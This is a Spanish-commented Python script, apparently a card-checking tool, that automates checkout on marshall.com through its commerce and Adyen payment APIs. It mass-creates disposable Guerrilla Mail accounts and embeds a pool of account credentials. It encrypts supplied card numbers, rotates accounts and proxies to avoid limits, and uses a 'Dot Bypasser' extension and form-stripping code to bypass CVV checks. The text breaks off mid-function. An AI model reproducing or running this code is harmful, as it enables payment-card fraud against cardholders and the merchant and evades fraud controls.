#!/usr/bin/env python3
"""
Marshall.com Checkout v1 - Con Guerrilla Mail
==============================================
Usa Playwright para navegar + API requests para el checkout.
Integra Guerrilla Mail para crear cuentas temporales automáticamente.
"""

import json, re, sys, base64, hashlib, secrets, time, os, tempfile, atexit
from html.parser import HTMLParser
import requests
import random
import string

try:
    sys.stdout.reconfigure(errors="replace")
    sys.stderr.reconfigure(errors="replace")
except Exception:
    pass

# --- Colores de consola (Windows/PowerShell) ---
try:
    import colorama
    colorama.init()  # traduce ANSI a colores nativos en Windows
except Exception:
    try:
        import ctypes
        _k32 = ctypes.windll.kernel32
        _hout = _k32.GetStdHandle(-11)  # STD_OUTPUT_HANDLE
        _mode = ctypes.c_ulong()
        if _k32.GetConsoleMode(_hout, ctypes.byref(_mode)):
            _k32.SetConsoleMode(_hout, _mode.value | 0x0004)  # ENABLE_VIRTUAL_TERMINAL_PROCESSING
    except Exception:
        pass

GREEN = "\033[92m"
RED = "\033[91m"
BOLD = "\033[1m"
RESET = "\033[0m"


def _c(text, color):
    return f"{color}{text}{RESET}"


def _proxy_env():
    """Devuelve la proxy de ADYEN_PROXY (ip:port:user:pass) o None."""
    p = os.environ.get("ADYEN_PROXY", "").strip()
    if not p or len(p.split(":")) != 4:
        return None
    host, port, user, pwd = p.split(":")
    return {"server": f"http://{host}:{port}", "username": user, "password": pwd}


def _session_proxies(px):
    if not px:
        return None
    host = px["server"].split("//", 1)[-1]
    url = f"http://{px['username']}:{px['password']}@{host}"
    return {"http": url, "https": url}


def _json_or_none(r):
    """JSON tolerante: devuelve None si la respuesta no es JSON."""
    try:
        return r.json()
    except Exception:
        return None

# Config
ORG_ID = "f_ecom_bcql_prd"
CLIENT_ID = "7d5c764e-82fb-4b31-95f3-37e2c175b4c4"
CHANNEL_ID = "Marshall-US"
SITE_ID = "Marshall-US"
REDIRECT_URI = "https://www.marshall.com/callback"
PROXY = "https://www.marshall.com/mobify/proxy/api"
PRODUCT_ID = "1006704"
BASE = "https://www.marshall.com"
ADYEN_KEY = "live_DDX7XMXVMRD65PRNG3JO6HBCMQK2YT2J"

# Guerrilla Mail - generación de emails aleatorios
GUERRILLA_DOMAINS = ["guerrillamail.com", "guerrillamailblock.com", "grr.la"]
MAX_VERIFICATIONS_PER_ACCOUNT = 10
ACCOUNT_FILE = os.environ.get("ADYEN_ACCOUNT_FILE") or "account.json"
POOL_URL = "https://raw.githubusercontent.com/xhenryx18/AdyenHache/main/adyen-checkout/marshall_accounts.json"
USADAS_FILE = os.environ.get("ADYEN_CUENTAS_USADAS") or os.path.join(
    os.path.dirname(os.path.abspath(ACCOUNT_FILE)), "cuentas_usadas.json")
POOL_CACHE = os.environ.get("ADYEN_POOL_CACHE") or os.path.join(
    os.path.dirname(os.path.abspath(ACCOUNT_FILE)), "pool_cache.json")

# Pool integrado: se usa si no hay cache ni acceso a GitHub
POOL_EMBEBIDO = [
    {"email": "ihvbrjld@guerrillamailblock.com", "password": "nK8*YOK!jUK&"},
    {"email": "xeeogtpd@guerrillamailblock.com", "password": "onbl0QP&q&a5"},
    {"email": "wesekfkg@guerrillamailblock.com", "password": "RbqDS9cC4!og"},
    {"email": "xyjomiya@guerrillamailblock.com", "password": "mh&g5Mzg4flR"},
    {"email": "wspiodxp@guerrillamailblock.com", "password": "AHG7H#%v#*thYR"},
    {"email": "vmxghtvb@guerrillamailblock.com", "password": "sPzqQXl$W6BwI8"},
    {"email": "vaadifpf@guerrillamailblock.com", "password": "lwT#wkMFJk6Dit"},
    {"email": "fjokyett@guerrillamailblock.com", "password": "NTR^OM9@CVj8hM"},
    {"email": "iyszalcl@guerrillamailblock.com", "password": "C5Fh58DhH%zF4a"},
    {"email": "tonestrt@guerrillamailblock.com", "password": "U3i3YkQtK#QE79"},
]


def _leer_cuentas_usadas():
    try:
        with open(USADAS_FILE, encoding="utf-8") as f:
            data = json.load(f)
        return set(data if isinstance(data, list) else [])
    except Exception:
        return set()


def _marcar_cuenta_usada(email):
    if not email:
        return
    usadas = _leer_cuentas_usadas()
    usadas.add(email)
    try:
        with open(USADAS_FILE, "w", encoding="utf-8") as f:
            json.dump(sorted(usadas), f, ensure_ascii=False)
    except Exception:
        pass


def _guardar_pool_cache(cuentas):
    try:
        with open(POOL_CACHE, "w", encoding="utf-8") as f:
            json.dump({"accounts": cuentas}, f, ensure_ascii=False)
    except Exception:
        pass


def _cargar_pool_cache():
    try:
        with open(POOL_CACHE, encoding="utf-8-sig") as f:
            data = json.load(f)
        return [c for c in data.get("accounts", []) if c.get("email") and c.get("password")]
    except Exception:
        return []


def descargar_pool_cuentas():
    """Descarga el pool de cuentas pre-creadas desde GitHub (con cache local)."""
    try:
        r = requests.get(POOL_URL, timeout=20)
        if r.status_code == 200:
            cuentas = (_json_or_none(r) or {}).get("accounts", [])
            cuentas = [c for c in cuentas if c.get("email") and c.get("password")]
            if cuentas:
                _guardar_pool_cache(cuentas)
                return cuentas
            print("  [WARN] Pool vacio en GitHub")
        else:
            print(f"  [WARN] Pool HTTP {r.status_code}")
    except Exception as e:
        print(f"  [WARN] No se pudo descargar el pool: {type(e).__name__}: {e}")
    cache = _cargar_pool_cache()
    if cache:
        print(f"  [INFO] Usando pool en cache ({len(cache)} cuentas)")
        return cache
    if POOL_EMBEBIDO:
        print(f"  [INFO] Usando pool integrado ({len(POOL_EMBEBIDO)} cuentas)")
        return list(POOL_EMBEBIDO)
    return []


def usar_cuenta_del_pool():
    """Activa una cuenta del pool de GitHub que no este agotada."""
    global _current_email, _current_password, _verification_count
    pool = descargar_pool_cuentas()
    if not pool:
        return False
    usadas = _leer_cuentas_usadas()
    for c in pool:
        email = c["email"]
        if email in usadas:
            continue
        _current_email = email
        _current_password = c["password"]
        _verification_count = 0
        guardar_cuenta()
        print(f"  [OK] Cuenta del pool activada: {email}")
        return True
    print("  [WARN] No quedan cuentas disponibles en el pool")
    return False

# Variables globales
_current_email = None
_current_password = None
_verification_count = 0
_gm_session = None  # requests.Session for Guerrilla Mail (maintains PHPSESSID)

ADDR = {
    "firstName": "John", "lastName": "Smith",
    "address1": "123 Main Street", "city": "Los Angeles",
    "stateCode": "CA", "postalCode": "90001",
    "countryCode": "US", "phone": "5551234567"
}


def generar_password():
    """Genera una password aleatoria segura (con mayus, minus, numero y simbolo)."""
    chars = string.ascii_letters + string.digits + "!@#$%^&*"
    simbolos = "!@#$%^&*"
    while True:
        pwd = ''.join(random.choice(chars) for _ in range(14))
        if (any(c.islower() for c in pwd) and any(c.isupper() for c in pwd)
                and any(c.isdigit() for c in pwd) and any(c in simbolos for c in pwd)):
            return pwd


def cargar_cuenta_guardada():
    """Carga la cuenta guardada desde el archivo JSON si existe."""
    global _current_email, _current_password, _verification_count
    
    if not os.path.exists(ACCOUNT_FILE):
        return False
    
    try:
        with open(ACCOUNT_FILE, 'r', encoding='utf-8-sig') as f:
            data = json.load(f)
        
        _current_email = data.get('email')
        _current_password = data.get('password')
        _verification_count = data.get('verification_count', 0)
        
        if _current_email and _current_password and _verification_count < MAX_VERIFICATIONS_PER_ACCOUNT:
            print(f"  [OK] Cuenta cargada desde archivo: {_current_email}")
            print(f"  [INFO] Verificaciones usadas: {_verification_count}/{MAX_VERIFICATIONS_PER_ACCOUNT}")
            return True
        else:
            print(f"  [INFO] Cuenta guardada agotada o incompleta, creando nueva...")
            return False
    except Exception as e:
        print(f"  [WARN] Error cargando cuenta guardada: {e}")
        return False


def guardar_cuenta():
    """Guarda la cuenta actual en el archivo JSON."""
    global _current_email, _current_password, _verification_count
    
    try:
        data = {
            'email': _current_email,
            'password': _current_password,
            'verification_count': _verification_count
        }
        with open(ACCOUNT_FILE, 'w', encoding='utf-8') as f:
            json.dump(data, f, indent=2, ensure_ascii=False)
        print(f"  [OK] Cuenta guardada en {ACCOUNT_FILE}")
    except Exception as e:
        print(f"  [WARN] Error guardando cuenta: {e}")


def obtener_email_guerrilla():
    """Crea una sesión en Guerrilla Mail y obtiene una dirección de email."""
    global _current_email, _current_password, _verification_count, _gm_session
    
    if _gm_session is None:
        _gm_session = requests.Session()
        _gm_session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept-Language': 'en'
        })
    
    r = _gm_session.get(
        'https://api.guerrillamail.com/ajax.php',
        params={'f': 'get_email_address', 'ip': '127.0.0.1', 'agent': 'Mozilla_foo'},
        timeout=10
    )
    
    if r.status_code == 200:
        data = _json_or_none(r) or {}
        _current_email = data.get('email_addr')
        if not _current_email:
            raise Exception("Guerrilla Mail no devolvio email_addr")
        _current_password = generar_password()
        _verification_count = 0
        print(f"  [OK] Nueva cuenta generada: {_current_email}")
        print(f"  [INFO] Password: {_current_password}")
        print(f"  [INFO] Límite: {MAX_VERIFICATIONS_PER_ACCOUNT} verificaciones")
        return _current_email, _current_password
    else:
        raise Exception(f"Guerrilla Mail API error: {r.status_code}")


def crear_cuenta_marshall(s=None):
    """Registra una cuenta nueva en Marshall.com y verifica el email."""
    global _current_email, _current_password, _gm_session
    
    reg_url = f"{BASE}/mobify/proxy/ocapi/on/demandware.store/Sites-Marshall-US-Site/en_US/Account-SubmitRegistrationPwa"
    
    data = {
        "firstName": ADDR["firstName"],
        "lastName": ADDR["lastName"],
        "email": _current_email,
        "acceptsMarketing": "false",
        "registrationSource": "navigation",
    }
    
    try:
        h = {"Accept-Encoding": "identity", "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"}
        if s is not None:
            r = s.post(reg_url, data=data, timeout=20, headers=h)
        else:
            r = requests.post(reg_url, data=data, timeout=20, headers=h)
        txt = r.text.replace(" ", "")
        ok = r.status_code == 200 and '"success":true' in txt
        print(f"  [INFO] Registro: status={r.status_code} body={r.text[:120].replace(chr(10),' ')}")
        if not ok:
            print(f"  [WARN] Registro rechazado: {r.status_code} - {r.text[:150]}")
            return False
    except Exception as e:
        print(f"  [ERROR] Excepción en registro: {e}")
        return False
    
    print(f"  [OK] Cuenta registrada en Marshall.com: {_current_email}")
    
    # Esperar email de verificación
    print(f"  [INFO] Esperando email de verificación...")
    activate_link = None
    for attempt in range(10):
        time.sleep(3)
        r2 = _gm_session.get(
            'https://api.guerrillamail.com/ajax.php',
            params={'f': 'check_email', 'seq': 0},
            timeout=10
        )
        
        if r2.status_code != 200:
            continue
        
        emails = (_json_or_none(r2) or {}).get('list', [])
        for email in emails:
            subj = (email.get('mail_subject') or '')
            frm = (email.get('mail_from') or '')
            if 'marshall' in (subj + ' ' + frm).lower():
                # Extraer el link de activación del email
                email_id = email.get('mail_id')
                r3 = _gm_session.get(
                    'https://api.guerrillamail.com/ajax.php',
                    params={'f': 'fetch_email', 'email_id': email_id},
                    timeout=10
                )
                
                if r3.status_code == 200:
                    body = (_json_or_none(r3) or {}).get('mail_body', '')
                    # Buscar el link "Activate" (voyado redirect link)
                    matches = re.findall(r'marshall\.customer\.voyado\.com/link/[^\s"\'<>]+', body)
                    if matches:
                        # El primer link es el de la imagen, el segundo es el botón Activate
                        activate_link = 'https://' + matches[1] if len(matches) > 1 else 'https://' + matches[0]
                        print(f"  [OK] Link de activación encontrado")
                        break
        
        if activate_link:
            break
    
    if not activate_link:
        print(f"  [ERROR] No se recibió email de verificación")
        return False
    
    # Seguir el link de activación para obtener el token
    print(f"  [INFO] Verificando email...")
    r4 = requests.get(activate_link, allow_redirects=False, timeout=30, headers={'User-Agent': 'Mozilla/5.0'})
    
    if r4.status_code not in (301, 302):
        print(f"  [ERROR] Link de activación no redirige: {r4.status_code}")
        return False
    
    redirect_url = r4.headers.get('Location', '')
    token_match = re.search(r'token=([^&]+)', redirect_url)
    
    if not token_match:
        print(f"  [ERROR] No se encontró token en redirect URL")
        return False
    
    token = token_match.group(1)
    print(f"  [OK] Token obtenido: {token[:20]}...")
    
    # Configurar password con el token
    print(f"  [INFO] Configurando password...")
    save_url = f"{BASE}/mobify/proxy/ocapi/on/demandware.store/Sites-Marshall-US-Site/en_US/Account-SaveNewPasswordPwa"
    save_data = {
        'password': _current_password,
        'confirmPassword': _current_password,
        'token': token
    }
    
    r5 = requests.post(save_url, data=save_data, timeout=20, headers={'User-Agent': 'Mozilla/5.0', 'Accept-Encoding': 'identity'})
    
    if r5.status_code == 200 and '"success":true' in r5.text.replace(" ", ""):
        print(f"  [OK] Password configurado correctamente")
        guardar_cuenta()
        return True
    else:
        print(f"  [ERROR] Error al configurar password: {r5.status_code} - {r5.text[:150]}")
        return False


def verificar_rotacion_cuenta():
    """Verifica si necesita rotar la cuenta después de N verificaciones."""
    global _verification_count, _current_email, _current_password
    
    _verification_count += 1
    print(f"  [INFO] Verificación {_verification_count}/{MAX_VERIFICATIONS_PER_ACCOUNT}")
    guardar_cuenta()  # Actualizar contador en archivo
    
    if _verification_count >= MAX_VERIFICATIONS_PER_ACCOUNT:
        print(f"  [INFO] Límite alcanzado; esta cuenta queda marcada como usada")
        _marcar_cuenta_usada(_current_email)
        _current_email = None
        _current_password = None


# Extensión Chrome "Dot Bypasser" (bypass CVV) - carpeta local
EXTENSION_PATH = os.environ.get("ADYEN_EXTENSION_PATH") or r"C:\Users\hache\OneDrive\Desktop\ScriptsPy\dot-bypasser-4.6.6-chrome (1)"
EXTENSION_NAME = "Dot Bypasser"


def pkce():
    v = secrets.token_urlsafe(64)[:128]
    d = hashlib.sha256(v.encode()).digest()
    return v, base64.urlsafe_b64encode(d).rstrip(b"=").decode()


def hdrs(token=None):
    h = {"Content-Type": "application/json", "Origin": BASE,
         "sfdc_user_agent": "pwa-kit-react-sdk@3.18.1 commerce-sdk-react@5.2.1"}
    if token: h["Authorization"] = f"Bearer {token}"
    return h


def retry_post(s, url, **kw):
    """POST con reintento ante caídas de conexión (RemoteDisconnected, etc.)."""
    last = None
    for attempt in range(4):
        try:
            return s.post(url, **kw)
        except requests.exceptions.ConnectionError as e:
            last = e
            time.sleep(1 + attempt)
    raise last


def extract_code(r):
    loc = r.headers.get("Location", "")
    m = re.search(r"[?&]code=([^&]+)", loc) or re.search(r"[?&]code=([^&]+)", r.url)
    return m.group(1) if m else None


def do_auth(s):
    """Autenticación en Marshall.com con registro automático si es necesario."""
    global _current_email, _current_password
    
    # Si no hay cuenta activa, intentar cargar desde archivo o crear nueva
    if not _current_email:
        if not cargar_cuenta_guardada():
            obtener_email_guerrilla()
            crear_cuenta_marshall()
    
    print(f"  [INFO] Email: {_current_email}")
    
    s.get(f"{BASE}/us/en", allow_redirects=True)

    v1, c1 = pkce()
    r = s.get(f"{PROXY}/shopper/auth/v1/organizations/{ORG_ID}/oauth2/authorize",
              params={"redirect_uri": REDIRECT_URI, "response_type": "code",
                      "client_id": CLIENT_ID, "hint": "guest",
                      "channel_id": CHANNEL_ID, "code_challenge": c1},
              allow_redirects=False)
    code1 = extract_code(r)
    if not code1:
        raise RuntimeError(f"authorize sin code: status={r.status_code} body={r.text[:120]!r}")

    r = s.post(f"{PROXY}/shopper/auth/v1/organizations/{ORG_ID}/oauth2/token",
               data={"client_id": CLIENT_ID, "channel_id": CHANNEL_ID, "code": code1,
                     "code_verifier": v1, "grant_type": "authorization_code_pkce",
                     "redirect_uri": REDIRECT_URI, "dnt": "true"},
               headers={"Content-Type": "application/x-www-form-urlencoded", "Origin": BASE})
    if r.status_code != 200:
        raise RuntimeError(f"token1 status={r.status_code} body={r.text[:150]!r}")
    usid = (_json_or_none(r) or {}).get("usid", "")
    if not usid:
        raise RuntimeError(f"Login sin usid: status={r.status_code} body={r.text[:150]!r}")

    v2, c2 = pkce()
    creds = base64.b64encode(f"{_current_email}:{_current_password}".encode()).decode()
    r = s.post(f"{PROXY}/shopper/auth/v1/organizations/{ORG_ID}/oauth2/login",
               data={"redirect_uri": REDIRECT_URI, "client_id": CLIENT_ID,
                     "code_challenge": c2, "channel_id": CHANNEL_ID, "usid": usid},
               headers={"Content-Type": "application/x-www-form-urlencoded",
                        "Authorization": f"Basic {creds}", "Origin": BASE,
                        "sfdc_user_agent": "pwa-kit-react-sdk@3.18.1 commerce-sdk-react@5.2.1"},
               allow_redirects=False)
    code2 = extract_code(r)
    if not code2:
        raise RuntimeError(f"login sin code (cuenta invalida o bloqueada): status={r.status_code} body={r.text[:150]!r}")

    r = s.post(f"{PROXY}/shopper/auth/v1/organizations/{ORG_ID}/oauth2/token",
               data={"client_id": CLIENT_ID, "channel_id": CHANNEL_ID, "code": code2,
                     "code_verifier": v2, "grant_type": "authorization_code_pkce",
                     "organizationId": ORG_ID, "redirect_uri": REDIRECT_URI,
                     "usid": usid, "dnt": "true"},
               headers={"Content-Type": "application/x-www-form-urlencoded", "Origin": BASE})
    if r.status_code != 200:
        raise RuntimeError(f"token2 status={r.status_code} body={r.text[:150]!r}")

    t = _json_or_none(r) or {}
    if not t.get("access_token"):
        raise RuntimeError("Login sin access_token")
    return t.get("access_token"), t.get("customer_id")


def do_basket(s, token, cid):
    r = s.get(f"{PROXY}/customer/shopper-customers/v1/organizations/{ORG_ID}/customers/{cid}/baskets",
              params={"siteId": SITE_ID}, headers=hdrs(token))
    if r.status_code == 200:
        for b in (_json_or_none(r) or {}).get("baskets", []):
            bid = b.get("basketId", "")
            try:
                br = s.get(f"{PROXY}/checkout/shopper-baskets/v1/organizations/{ORG_ID}/baskets/{bid}",
                           params={"siteId": SITE_ID, "locale": "en-US"}, headers=hdrs(token))
                if br.status_code == 200:
                    bd = _json_or_none(br) or {}
                    for it in bd.get("productItems", []):
                        iid = it.get("itemId")
                        if iid:
                            try: s.delete(f"{PROXY}/checkout/shopper-baskets/v1/organizations/{ORG_ID}/baskets/{bid}/items/{iid}",
                                          params={"siteId": SITE_ID, "locale": "en-US"}, headers=hdrs(token))
                            except: pass
                    for pi in bd.get("paymentInstruments", []):
                        pid = pi.get("paymentInstrumentId")
                        if pid:
                            try: s.delete(f"{PROXY}/checkout/shopper-baskets/v1/organizations/{ORG_ID}/baskets/{bid}/payment-instruments/{pid}",
                                          params={"siteId": SITE_ID, "locale": "en-US"}, headers=hdrs(token))
                            except: pass
                s.delete(f"{PROXY}/checkout/shopper-baskets/v1/organizations/{ORG_ID}/baskets/{bid}",
                         params={"siteId": SITE_ID}, headers=hdrs(token))
            except: pass

    r = s.post(f"{PROXY}/checkout/shopper-baskets/v1/organizations/{ORG_ID}/baskets",
               params={"siteId": SITE_ID, "locale": "en-US"}, json={}, headers=hdrs(token))
    if r.status_code == 200:
        bid = (_json_or_none(r) or {}).get("basketId")
        return bid
    try:
        ids = (_json_or_none(r) or {}).get("basketIds", "")
        if ids:
            bid = ids.split(",")[0].strip()
            return bid
    except: pass
    return None


ITEM_CANDIDATES = [PRODUCT_ID, "1006703", "1006705"]


def do_add_item(s, token, bid):
    for pid in ITEM_CANDIDATES:
        r = s.post(f"{PROXY}/checkout/shopper-baskets/v1/organizations/{ORG_ID}/baskets/{bid}/items",
                   params={"siteId": SITE_ID, "locale": "en-US"},
                   json=[{"productId": pid, "quantity": 1, "price": 4.99}], headers=hdrs(token))
        if r.status_code == 200:
            d = _json_or_none(r) or {}
            return d
    return None


def do_shipping_billing(s, token, bid):
    s.patch(f"{PROXY}/checkout/shopper-baskets/v1/organizations/{ORG_ID}/baskets/{bid}",
            params={"siteId": SITE_ID, "locale": "en-US"},
            json={"customerInfo": {"email": _current_email}}, headers=hdrs(token))
    s.put(f"{PROXY}/checkout/shopper-baskets/v1/organizations/{ORG_ID}/baskets/{bid}/shipments/me/shipping-address",
          params={"siteId": SITE_ID, "locale": "en-US"}, json=ADDR, headers=hdrs(token))
    s.put(f"{PROXY}/checkout/shopper-baskets/v1/organizations/{ORG_ID}/baskets/{bid}/shipments/me/shipping-method",
          params={"siteId": SITE_ID, "locale": "en-US"}, json={"id": "Fedex 2DAY"}, headers=hdrs(token))
    s.put(f"{PROXY}/checkout/shopper-baskets/v1/organizations/{ORG_ID}/baskets/{bid}/billing-address",
          params={"siteId": SITE_ID, "locale": "en-US"}, json=ADDR, headers=hdrs(token))


ADYEN_BASE = "https://checkoutshopper-live.adyen.com/checkoutshopper"

from cryptography.hazmat.primitives.asymmetric import rsa


def _fetch_adyen_pubkey():
    """Obtiene la clave pública de Adyen (secured fields) para encriptar campos."""
    url = (f"{ADYEN_BASE}/securedfields/{ADYEN_KEY}/6.1.0/securedFields.html"
           f"?type=card&d=aHR0cHM6Ly9uZXh0b3J5LmNvbQ==")
    r = requests.get(url, timeout=30, headers={"Origin": BASE})
    if r.status_code != 200:
        raise RuntimeError(f"securedfields: {r.status_code}")
    ks = re.findall(r"10001\|[0-9A-Fa-f]+", r.text)
    if not ks:
        raise RuntimeError("no Adyen public key found")
    e_hex, n_hex = ks[0].split("|")
    if len(e_hex) % 2: e_hex = "0" + e_hex
    if len(n_hex) % 2: n_hex = "0" + n_hex
    return e_hex, n_hex


def _encrypt_field(field_name, value, e_hex, n_hex):
    """Cifra un campo con el esquema JWE de Adyen CSE (RSA-OAEP SHA-1 + A256CBC-HS512)."""
    from datetime import datetime, timezone
    from cryptography.hazmat.primitives import hashes, hmac as crypto_hmac, padding as sym_padding
    from cryptography.hazmat.primitives.asymmetric import padding
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

    gen_time = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.") + f"{int(time.time()*1000)%1000:03d}Z"
    payload = json.dumps({field_name: value, "generationtime": gen_time}, separators=(",", ":"))
    protected = '{"alg":"RSA-OAEP","enc":"A256CBC-HS512","version":"1"}'
    protected_b64 = base64.urlsafe_b64encode(protected.encode()).rstrip(b"=").decode()
    pub_key = rsa.RSAPublicNumbers(int(e_hex, 16), int(n_hex, 16)).public_key()
    cek = os.urandom(64)
    mac_key, enc_key = cek[:32], cek[32:]
    encrypted_key = pub_key.encrypt(cek, padding.OAEP(mgf=padding.MGF1(algorithm=hashes.SHA1()), algorithm=hashes.SHA1(), label=None))
    iv = os.urandom(16)
    padder = sym_padding.PKCS7(128).padder()
    padded = padder.update(payload.encode()) + padder.finalize()
    enc_ctx = Cipher(algorithms.AES(enc_key), modes.CBC(iv)).encryptor()
    ct = enc_ctx.update(padded) + enc_ctx.finalize()
    aad = protected_b64.encode("ascii")
    al = (len(aad) * 8).to_bytes(8, "big")
    hm = crypto_hmac.HMAC(mac_key, hashes.SHA512())
    hm.update(aad + iv + ct + al)
    tag = hm.finalize()[:32]
    b64 = lambda x: base64.urlsafe_b64encode(x).rstrip(b"=").decode()
    return f"{protected_b64}.{b64(encrypted_key)}.{b64(iv)}.{b64(ct)}.{b64(tag)}"


def adyen_encrypt(cc_number, exp_month, exp_year, cvv, holder):
    """Encripta los datos del CC sin Playwright (port de adyen-chk)."""
    if len(exp_year) == 2:
        exp_year = f"20{exp_year}"
    exp_month = str(exp_month).zfill(2)
    e_hex, n_hex = _fetch_adyen_pubkey()
    num = cc_number.replace(" ", "")
    brand = "visa" if num.startswith("4") else ("mastercard" if num[:1] == "5" else ("amex" if num[:2] in ("34", "37") else ("discover" if num.startswith("6") else "visa")))
    enc = {
        "type": "scheme",
        "brand": brand,
        "holderName": holder or "",
        "encryptedCardNumber": _encrypt_field("number", cc_number, e_hex, n_hex),
        "encryptedExpiryMonth": _encrypt_field("expiryMonth", exp_month, e_hex, n_hex),
        "encryptedExpiryYear": _encrypt_field("expiryYear", exp_year, e_hex, n_hex),
        "encryptedSecurityCode": _encrypt_field("cvc", cvv, e_hex, n_hex),
    }
    return enc


def _state_data(enc):
    """adyenStateData con la estructura que envía el componente de Adyen."""
    return {
        "paymentMethod": {
            "type": "scheme",
            "holderName": enc.get("holderName", ""),
            "encryptedCardNumber": enc.get("encryptedCardNumber", ""),
            "encryptedExpiryMonth": enc.get("encryptedExpiryMonth", ""),
            "encryptedExpiryYear": enc.get("encryptedExpiryYear", ""),
            "encryptedSecurityCode": enc.get("encryptedSecurityCode", ""),
            "brand": enc.get("brand", "visa"),
        },
        "browserInfo": {
            "acceptHeader": "*/*",
            "colorDepth": 24,
            "language": "en-US",
            "javaEnabled": False,
            "screenHeight": 864,
            "screenWidth": 1536,
            "userAgent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
            "timeZoneOffset": 300
        },
        "origin": BASE,
        "clientStateDataIndicator": True
    }


def do_payment(s, token, bid, enc):

    if enc:
        adyen_state_data = _state_data(enc)

        pi = {
            "paymentMethodId": "AdyenComponent",
            "c_adyenStateData": json.dumps(adyen_state_data)
        }

        r = retry_post(s, f"{PROXY}/checkout/shopper-baskets/v1/organizations/{ORG_ID}/baskets/{bid}/payment-instruments",
                       params={"siteId": SITE_ID, "locale": "en-US"}, json=pi, headers=hdrs(token))
        if r.status_code in (200, 201):
            return _json_or_none(r) or {}

        # Fallback
        pi2 = {"paymentMethodId": "AdyenComponent"}
        r2 = retry_post(s, f"{PROXY}/checkout/shopper-baskets/v1/organizations/{ORG_ID}/baskets/{bid}/payment-instruments",
                        params={"siteId": SITE_ID, "locale": "en-US"}, json=pi2, headers=hdrs(token))
        if r2.status_code in (200,201):
            return _json_or_none(r2) or {}
        return None
    else:
        pi = {"paymentMethodId": "AdyenComponent"}
        r = retry_post(s, f"{PROXY}/checkout/shopper-baskets/v1/organizations/{ORG_ID}/baskets/{bid}/payment-instruments",
                       params={"siteId": SITE_ID, "locale": "en-US"}, json=pi, headers=hdrs(token))
        if r.status_code in (200,201):
            return _json_or_none(r) or {}
        return None


def do_order(s, token, bid):
    r = retry_post(s, f"{PROXY}/checkout/shopper-orders/v1/organizations/{ORG_ID}/orders",
                   params={"siteId": SITE_ID, "locale": "en-US"},
                   json={"basketId": bid}, headers=hdrs(token))
    if r.status_code in (200,201):
        return _json_or_none(r) or {}
    return {"error": r.status_code, "body": r.text[:2000]}


class _BillingForm(HTMLParser):
    """Recolecta los campos del formulario #dwfrm_billing de la página de checkout."""

    def __init__(self):
        super().__init__()
        self.fields = []
        self._select = None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "input" and a.get("name"):
            self.fields.append([a["name"], a.get("value", "")])
        elif tag == "select" and a.get("name"):
            self._select = [a["name"], None]
        elif tag == "option" and self._select is not None:
            if "selected" in a or self._select[1] is None:
                self._select[1] = a.get("value", "")

    def handle_endtag(self, tag):
        if tag == "select" and self._select is not None:
            self.fields.append(self._select)
            self._select = None


def _find_url(node):
    """Busca la primera URL http(s) dentro de una acción de Adyen."""
    if isinstance(node, dict):
        u = node.get("url")
        if isinstance(u, str) and u.startswith("http"):
            return u
        for v in node.values():
            r = _find_url(v)
            if r:
                return r
    elif isinstance(node, list):
        for v in node:
            r = _find_url(v)
            if r:
                return r
    return None


CVV_FIELD_RE = re.compile(r"(cvv|cvc|security[_-]?code)$", re.I)


def _strip_cvv_fields(data):
    """Quita del data del formulario los campos de CVV (bypass del CVV),
    replicando la acción de la extensión Dot Bypasser."""
    return {k: v for k, v in data.items() if not CVV_FIELD_RE.search(k)}


# ---------------------------------------------------------------------------
# Integración de la extensión "Dot Bypasser" (bypass CVV)
# ---------------------------------------------------------------------------

_PW = None


def _get_playwright():
    """Devuelve (creando si hace falta) el driver global de Playwright,
    para que el BrowserContext no se cierre al salir del with."""
    global _PW
    if _PW is None:
        from playwright.sync_api import sync_playwright
        _PW = sync_playwright().start()
    return _PW


def cerrar_extension():
    """Detiene el driver de Playwright (cleanup al salir)."""
    global _PW
    if _PW is not None:
        try:
            _PW.stop()
        except Exception:
            pass
        _PW = None


atexit.register(cerrar_extension)


def do_checkout_browser_full(session, cc_number, cc_exp_month, cc_exp_year, cc_cvv, holder_name, address_data, email, password):
    """
    Completar checkout en el navegador con la extensión Dot Bypasser.
    La extensión bypaseará el CVV automáticamente.
    
    Args:
        session: requests.Session con cookies de autenticación
        cc_number: Número de tarjeta
        cc_exp_month: Mes de expiración (MM)
        cc_exp_year: Año de expiración (YYYY o YY)
        cc_cvv: Código de seguridad (no se usa, la extensión lo bypasea)
        holder_name: Nombre del titular
        address_data: Dict con firstName, lastName, address1, address2, city, stateCode, postalCode, countryCode
        email: Email del cliente
        password: Password del cliente
    
    Returns:
        dict con el resultado del checkout real del servidor
    """
    import tempfile
    from playwright.sync_api import sync_playwright
    
    # Configurar contexto persistente con la extensión
    temp_dir = tempfile.mkdtemp(prefix="marshall_checkout_")
    
    try:
        with sync_playwright() as p:
            # Lanzar browser con la extensión (persistent context)
            px = _proxy_env()
            pw_args = {"proxy": px} if px else {}
            context = p.chromium.launch_persistent_context(
                user_data_dir=temp_dir,
                channel="chromium",  # Chromium completo: required for extensions in headless
                args=[
                    f"--disable-extensions-except={EXTENSION_PATH}",
                    f"--load-extension={EXTENSION_PATH}",
                    "--no-sandbox",
                    "--disable-setuid-sandbox"
                ],
                user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
                headless=True,
                **pw_args
            )
            
            # Copiar cookies de la sesión requests al browser
            if session:
                cookies_to_add = []
                for cookie in session.cookies:
                    domain = cookie.domain
                    if domain and not domain.startswith('.'):
                        domain = '.' + domain
                    
                    cookie_dict = {
                        'name': cookie.name,
                        'value': cookie.value,
                        'domain': domain,
                        'path': cookie.path or '/',
                    }
                    
                    if hasattr(cookie, 'secure') and cookie.secure:
                        cookie_dict['secure'] = True
                    if hasattr(cookie, 'rest') and 'HttpOnly' in cookie.rest:
                        cookie_dict['httpOnly'] = True
                    
                    cookies_to_add.append(cookie_dict)
                
                if cookies_to_add:
                    try:
                        context.add_cookies(cookies_to_add)
                    except:
                        pass
            
            page = context.pages[0] if context.pages else context.new_page()
            
            # Navegar al checkout
